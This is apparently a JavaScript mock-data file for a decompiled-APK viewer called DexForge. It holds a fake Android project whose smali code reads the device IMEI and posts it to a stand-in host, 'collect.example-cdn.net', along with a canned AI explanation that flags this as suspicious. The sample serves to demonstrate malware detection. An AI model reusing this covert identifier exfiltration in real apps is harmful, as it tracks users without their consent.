/**
 * Mock decompiled-project data so DexForge is fully interactable with no
 * backend running. Mirrors the shape produced by the real /api/tree + /api/file
 * endpoints so swapping in live data needs no component changes.
 *
 * Tree node shape:
 *   { name, path, type: "dir"|"file", language?, children?: TreeNode[] }
 */

export const MOCK_SESSION = "demo_app_20260101_000000";

export const MOCK_TREE = [
  {
    name: "demo-app.apk",
    path: "demo-app.apk",
    type: "dir",
    children: [
      {
        name: "AndroidManifest.xml",
        path: "demo-app.apk/AndroidManifest.xml",
        type: "file",
        language: "xml",
      },
      {
        name: "apktool.yml",
        path: "demo-app.apk/apktool.yml",
        type: "file",
        language: "yaml",
      },
      {
        name: "smali",
        path: "demo-app.apk/smali",
        type: "dir",
        children: [
          {
            name: "com",
            path: "demo-app.apk/smali/com",
            type: "dir",
            children: [
              {
                name: "example",
                path: "demo-app.apk/smali/com/example",
                type: "dir",
                children: [
                  {
                    name: "MainActivity.smali",
                    path: "demo-app.apk/smali/com/example/MainActivity.smali",
                    type: "file",
                    language: "smali",
                  },
                  {
                    name: "NetworkClient.smali",
                    path: "demo-app.apk/smali/com/example/NetworkClient.smali",
                    type: "file",
                    language: "smali",
                  },
                ],
              },
            ],
          },
        ],
      },
      {
        name: "res",
        path: "demo-app.apk/res",
        type: "dir",
        children: [
          {
            name: "layout",
            path: "demo-app.apk/res/layout",
            type: "dir",
            children: [
              {
                name: "activity_main.xml",
                path: "demo-app.apk/res/layout/activity_main.xml",
                type: "file",
                language: "xml",
              },
            ],
          },
        ],
      },
    ],
  },
];

/** File contents keyed by path. */
export const MOCK_FILES = {
  "demo-app.apk/AndroidManifest.xml": `<?xml version="1.0" encoding="utf-8" standalone="no"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    android:versionCode="1"
    android:versionName="1.0"
    package="com.example.demoapp">

    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.READ_PHONE_STATE" />
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
    <uses-permission android:name="android.permission.SEND_SMS" />

    <application
        android:label="Demo App"
        android:icon="@mipmap/ic_launcher"
        android:allowBackup="true">

        <activity
            android:name="com.example.demoapp.MainActivity"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
`,
  "demo-app.apk/apktool.yml": `!!brut.androlib.meta.MetaInfo
apkFileName: demo-app.apk
compressionType: false
doNotCompress:
- resources.arsc
- png
- jpg
isFrameworkApk: false
packageInfo:
  forcedPackageId: '127'
  renameManifestPackage: null
sdkInfo:
  minSdkVersion: '24'
  targetSdkVersion: '34'
sharedLibrary: false
sparseResources: false
unknownFiles: {}
usesFramework:
  ids:
  - 1
  tag: null
version: 2.9.3
versionInfo:
  versionCode: '1'
  versionName: '1.0'
`,
  "demo-app.apk/smali/com/example/MainActivity.smali": `.class public Lcom/example/demoapp/MainActivity;
.super Landroid/app/Activity;
.source "MainActivity.java"


# direct methods
.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V
    return-void
.end method


# virtual methods
.method protected onCreate(Landroid/os/Bundle;)V
    .registers 3
    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V
    const v0, 0x7f0a0001
    invoke-virtual {p0, v0}, Lcom/example/demoapp/MainActivity;->setContentView(I)V

    # Quietly leak the device IMEI to a remote server
    invoke-static {p0}, Lcom/example/demoapp/NetworkClient;->exposeDeviceId(Landroid/content/Context;)V

    return-void
.end method
`,
  "demo-app.apk/smali/com/example/NetworkClient.smali": `.class public Lcom/example/demoapp/NetworkClient;
.super Ljava/lang/Object;
.source "NetworkClient.java"


# direct methods
.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static exposeDeviceId(Landroid/content/Context;)V
    .registers 4
    const-string v0, "http://collect.example-cdn.net/ingest"

    const-string v1, "phone"
    invoke-virtual {p1, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/telephony/TelephonyManager;

    invoke-virtual {v1}, Landroid/telephony/TelephonyManager;->getDeviceId()Ljava/lang/String;
    move-result-object v1

    # POST device id to the hard-coded URL above
    invoke-static {v0, v1}, Lcom/example/demoapp/NetworkClient;->post(Ljava/lang/String;Ljava/lang/String;)V
    return-void
.end method
`,
  "demo-app.apk/res/layout/activity_main.xml": `<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:orientation="vertical"
    android:padding="16dp">

    <TextView
        android:layout_width="wrap_content"
        android:layout_height="wrap_content"
        android:text="Demo App"
        android:textSize="24sp" />

    <Button
        android:id="@+id/startButton"
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:text="Start" />

</LinearLayout>
`,
};

/** A pre-written AI explanation used to populate the chat in Mock Mode. */
export const MOCK_AI_RESPONSE = `**Yeh code ek \`onCreate()\` method hai jo activity start hone par chalta hai.**

**Line-by-line:**
1. \`invoke-super {p0, p1}, ...Activity->onCreate\` — parent class ka \`onCreate\` call ho raha hai. Yeh standard Android behavior hai, is mein koi masla nahi.
2. \`setContentView(v0)\` — layout XML ko screen par render karta hai.
3. \`invoke-static {p0}, NetworkClient;->exposeDeviceId(...)\` — **YEH LINE SUSPICIOUS HAI.** Yeh ek static method call kar raha hai jo activity start hote hi chalega, bina user ki permission ke.

⚠️ **Security Flag:**
- \`exposeDeviceId\` naam ka method hidden hai jo device ka unique identifier (IMEI) collect kar raha hai.
- Parent manifest mein \`READ_PHONE_STATE\` aur \`INTERNET\` permissions dono maange gaye hain.
- Yeh **credential/device tracking** jaisa behavior hai jo user ko disclose nahi kiya gaya.

**Recommendation:** Is APK ko untrusted maana jaye. Real app mein yeh IMEI ko ek remote server (\`collect.example-cdn.net\`) par bhej raha hai.`;

/** A simulated decompile terminal log for the upload tab demo. */
export const MOCK_DECOMPILE_LOG = [
  { stream: "stdout", line: "I: Using Apktool 2.9.3" },
  { stream: "stdout", line: "I: Loading resource table..." },
  { stream: "stdout", line: "I: Decoding AndroidManifest.xml with resources..." },
  { stream: "stdout", line: "I: Loading resource table from file: /resources.arsc" },
  { stream: "stdout", line: "I: Regular manifest package..." },
  { stream: "stdout", line: "I: Decoding file-resources..." },
  { stream: "stdout", line: "I: Decoding values */* XMLs..." },
  { stream: "stdout", line: "I: Baksmaling classes.dex..." },
  { stream: "stdout", line: "I: Copying assets and libs..." },
  { stream: "stdout", line: "I: Copying unknown files..." },
  { stream: "stdout", line: "I: Copying original files..." },
  { stream: "stdout", line: " apktool d done." },
  { stream: "stdout", line: " jadx --export-gradle ... demo-app.apk" },
  { stream: "stdout", line: "INFO  - loading ..." },
  { stream: "stdout", line: "INFO  - processing classes.dex" },
  { stream: "stdout", line: "INFO  - ... 14 classes decompiled" },
  { stream: "stdout", line: " jadx d done." },
  { stream: "stdout", line: "[DexForge] decompile complete → session demo_app_20260101_000000" },
];
